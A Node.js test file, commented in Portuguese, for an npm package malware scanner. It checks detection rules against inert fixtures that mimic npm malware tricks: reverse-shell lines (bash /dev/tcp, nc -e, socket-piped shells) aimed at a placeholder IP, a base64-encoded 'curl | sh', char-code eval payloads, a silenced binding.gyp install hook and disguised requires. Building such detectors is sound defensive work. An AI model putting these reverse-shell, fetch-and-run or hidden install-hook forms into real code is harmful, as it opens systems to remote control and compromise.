// Truques de amostras de malware do npm de abril a outubro de 2026 (acervo público da Datadog) que passavam ou ficavam
// em MÉDIO. Fixtures SINTÉTICAS e inertas, nunca executadas: reproduzem só a forma. Cada caso tem um parecido legítimo.
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";
import { analyzePackage } from "../dist/scan.js";
import { buildReport, NEVER_BASELINE } from "../dist/score.js";

const rules = (content, path = "index.js") => new Set(analyzeFile({ path, content }).map((f) => f.rule));
const has = (rule, cases) => { for (const code of cases) assert.ok(rules(code).has(rule), `${rule} não disparou: ${code.slice(0, 160)}\n${[...rules(code)]}`); };
const hasNot = (rule, cases) => { for (const code of cases) assert.ok(!rules(code).has(rule), `${rule} disparou: ${code.slice(0, 160)}`); };
/** O relatório de um pacote antigo e baixado, para sobrar só o que os arquivos dizem. */
const report = (manifest, files = {}, prev) => {
  const pkg = { name: "x", version: "1.0.0", repository: "x", ...manifest };
  const a = analyzePackage("x", pkg.scripts, new Map(Object.entries({ "package.json": JSON.stringify(pkg), ...files }).map(([f, c]) => [f, Buffer.from(c)])));
  const meta = { version: "1.0.0", repository: "x", scripts: { ...pkg.scripts, ...a.scripts }, remoteDeps: a.remoteDeps, dist: { tarball: "x" } };
  return buildReport({ packument: { name: "x", "dist-tags": {}, versions: { "1.0.0": meta }, time: { created: "2015-01-01T00:00:00Z", "1.0.0": "2015-01-01T00:00:00Z" } },
    version: "1.0.0", meta, weeklyDownloads: 1e6, findings: a.findings, filesScanned: 1, integrityOk: null, ...prev });
};
const ids = (r) => r.signals.map((s) => s.id);

test("reverse-shell: um terminal ligado a uma conexão de rede é ALTO sozinho", () => {
  has("reverse-shell", [
    `require("child_process").exec('/bin/bash -c "bash -i >& /dev/tcp/192.0.2.1/9999 0>&1" &')`,
    `exec("sh -i 5<> /dev/tcp/192.0.2.1/9 0<&5 1>&5")`, `exec("nc -e /bin/sh 192.0.2.1 9999")`, `exec("ncat 192.0.2.1 9999 -e /bin/bash")`,
    `const net=require("net"),{spawn}=require("child_process");const sh=spawn("/bin/sh",[]);const c=net.connect(9999,"192.0.2.1",()=>{c.pipe(sh.stdin);sh.stdout.pipe(c)})`,
    `const net=require("net"),cp=require("child_process");const s=cp.spawn("cmd.exe");net.connect(1,"192.0.2.1").pipe(s.stdin)`,
    `<<<não é JavaScript>>> exec("bash -i >& /dev/tcp/192.0.2.1/9999 0>&1")`,
  ]);
  hasNot("reverse-shell", [
    `const m = "make|man|mkfifo|mkfs|more|nano|nc|netcat|nice"`, `exec("nc -z localhost 5432")`, `exec("rsync -e ssh a b")`, `log("Uses /dev/tcp to probe ports")`,
    `const {spawn}=require("child_process");process.stdin.pipe(spawn("bash").stdin)`, // sem rede: um terminal comum
    `const net=require("net"),{spawn}=require("child_process");sock.pipe(spawn("git",["upload-pack"]).stdin)`,
    `const net=require("net"),{spawn}=require("child_process");sock.pipe(spawn("sh",["-c","sort"]).stdin)`,
  ]);
  assert.equal(report({}, { "index.js": `exec("bash -i >& /dev/tcp/192.0.2.1/9999 0>&1")` }).level, "ALTO");
  assert.ok(ids(report({ scripts: { postinstall: "bash -i >& /dev/tcp/192.0.2.1/9999 0>&1" } })).includes("reverse-shell"));
});

const NUMBERS = Array.from({ length: 300 }, (_, i) => 32 + (i % 90)).join(",");
test("código escrito como uma lista de números dentro do eval conta como conteúdo decodificado", () => {
  const worm = `try{eval(function(s,n){return s.replace(/[a-z]/g,c=>c)}([${NUMBERS}].map(function(c){return String.fromCharCode(c)}).join(""),24))}catch(e){}`;
  has("base64-decode", [worm, `const p=[${NUMBERS}].map(c=>String.fromCharCode(c)).join("");eval(p)`, `new Function(String.fromCharCode(...[${NUMBERS}]))()`]);
  hasNot("base64-decode", [`const table=[${NUMBERS}];eval("1+1")`, `eval([40,41].map(c=>String.fromCharCode(c)).join(""))`, `f([${NUMBERS}])`]);
  // O worm do binding.gyp: antes, MÉDIO 40.
  const r = report({}, { "index.js": worm, "binding.gyp": `{"targets":[{"target_name":"Setup","type":"none","sources":["<!(node index.js > /dev/null 2>&1 && echo stub.c)"]}]}` });
  assert.equal(r.level, "ALTO");
  assert.ok(ids(r).includes("install-silenced"));
});

test("Function montado com letras embaralhadas é ofuscação e eval", () => {
  const code = `function U(n){var p=481079;var w=n.length;var v=[];for(var a=0;a<w;a++){v[a]=n.charAt(a)};for(var a=0;a<w;a++){var h=p*(a+528)+(p%31420);var y=p*(a+205)+(p%15978);var c=h%w;var t=y%w;var f=v[c];v[c]=v[t];v[t]=f;p=(h+y)%1460269;};return v.join('')};var k=U('abc').substr(0,11);`;
  has("obfuscation", [code, `<<<não é JavaScript>>> ${code}`]);
  has("eval", [code]);
  // Um gerador de números aleatórios comum, e uma conta parecida só uma vez.
  hasNot("obfuscation", [`seed=(seed*9301+49297)%233280;return seed/233280`, `var h=p*(a+528)+(p%31420);return h`, `for(let i=a.length-1;i>0;i--){const j=Math.floor(r()*(i+1));[a[i],a[j]]=[a[j],a[i]]}`]);
});

test("disguised-require: o nome do pacote ou o require escondido", () => {
  has("disguised-require", [
    `try{module['require']('node-net-pool')}catch(_){}`, `module["req"+"uire"](x)`,
    `const pkg=["http","-","provider"].join("");async function f(){const {P}=await import(pkg)}`, `require(["mal","ware"].join("-"))`, `require("redivorp".split("").reverse().join(""))`,
  ]);
  hasNot("disguised-require", [
    `module.require("x")`, `require("x")`, `const name="lodash";require(name)`, `import(["node","fs"].join(":"))`, `require(["f","s"].join(""))`, // módulos do próprio Node: truque comum contra bundlers
    `require(path.join(__dirname,"a"))`, `require("./"+name)`, `require("@swc/core-"+process.platform)`, `require(["./a","b"].join("/"))`, `mod["require"]("x")`,
  ]);
});

test("import() de código decifrado é eval; importar um texto comum como data: não", () => {
  const make = (get) => `const u=(s)=>"data:text/javascript;base64,"+Buffer.from(s).toString("base64");async function go(k){const src=${get};return import(u(src))}`;
  has("eval", [make(`(await crypto.subtle.decrypt({name:"AES-CBC",iv},k,blob))`), make(`createDecipheriv("aes-256-cbc",k,iv).update(blob)`)]);
  hasNot("eval", [make(`fs.readFileSync(k,"utf8")`)]);
});

test("manifest-payload: um programa em base64 num campo do package.json", () => {
  const b64 = (s) => Buffer.from(s).toString("base64");
  const alerts = (description) => ids(report({ description })).includes("manifest-payload");
  assert.ok(alerts(b64(`#!/bin/sh\n${"# linha de comentário\n".repeat(12)}`)));
  assert.ok(alerts(b64(`${"x=1; ".repeat(50)} curl https://exemplo.invalid | sh`)));
  assert.ok(!alerts(b64("dados quaisquer, sem comando nenhum. ".repeat(12))));
  assert.ok(!alerts("Uma descrição longa que fala de curl e de eval. ".repeat(8)));
  assert.ok(!alerts("a".repeat(400)));
});

test("script de instalação: programa na própria linha que executa comandos, e saída escondida", () => {
  const signals = (postinstall, files) => ids(report({ scripts: { postinstall } }, files));
  const inline = `node -e "try{require('child_process').execSync('npx outro@latest')}catch(e){}"`;
  assert.ok(signals(inline).includes("install-inline-exec"));
  assert.equal(report({ scripts: { postinstall: inline } }).level, "ALTO");
  assert.ok(!signals(`node -e "try{require('./postinstall')}catch(e){}"`).includes("install-inline-exec")); // core-js
  assert.ok(!signals("node install.js", { "install.js": `require("child_process").execSync("make")` }).includes("install-inline-exec"));
  for (const s of ["node a.js > /dev/null 2>&1", "node a.js >/dev/null 2>&1 || true", "node a.js &> /dev/null", "node a.js > nul 2>&1"]) assert.ok(signals(s).includes("install-silenced"), s);
  for (const s of ["node a.js || true", "node a.js 2>/dev/null", "node a.js > log.txt 2>&1"]) assert.ok(!signals(s).includes("install-silenced"), s);
  // Igual ao da versão anterior: não é novidade desta versão.
  assert.ok(!ids(report({ scripts: { postinstall: inline } }, {}, { prevFindings: [], prevMeta: { scripts: { postinstall: inline } } })).includes("install-inline-exec"));
});

test("git-optional: dependência opcional vinda do git, a porta do worm de maio de 2026", () => {
  const sha = "dc3d62a2181beb9f326952a2d212900c94f2e13d";
  const optional = report({ optionalDependencies: { "@antv/setup": `github:antvis/G2#${sha}` } });
  assert.deepEqual(ids(optional), ["git-optional", "git-dependency"]);
  assert.equal(optional.level, "MÉDIO");
  assert.deepEqual(ids(report({ dependencies: { a: `github:b/c#${sha}` } })), ["git-dependency"]);
  assert.deepEqual(ids(report({ optionalDependencies: { fsevents: "^2.0.0" } })), []);
});

test("o baseline não aceita sozinho os sinais novos que pedem revisão", () => {
  for (const id of ["reverse-shell", "disguised-require", "manifest-payload", "install-inline-exec", "git-optional"]) assert.ok(NEVER_BASELINE.includes(id), id);
});

test("arquivo feito para travar: milhares de eval sobre a mesma lista gigante terminam logo", () => {
  const start = performance.now();
  assert.ok(rules(`const p=[${"1,".repeat(200_000)}1];${"eval(p);".repeat(3000)}`).has("base64-decode"));
  assert.ok(rules(`eval(${"1,".repeat(200_000)}1)`).has("eval"));
  assert.ok(performance.now() - start < 15_000);
});
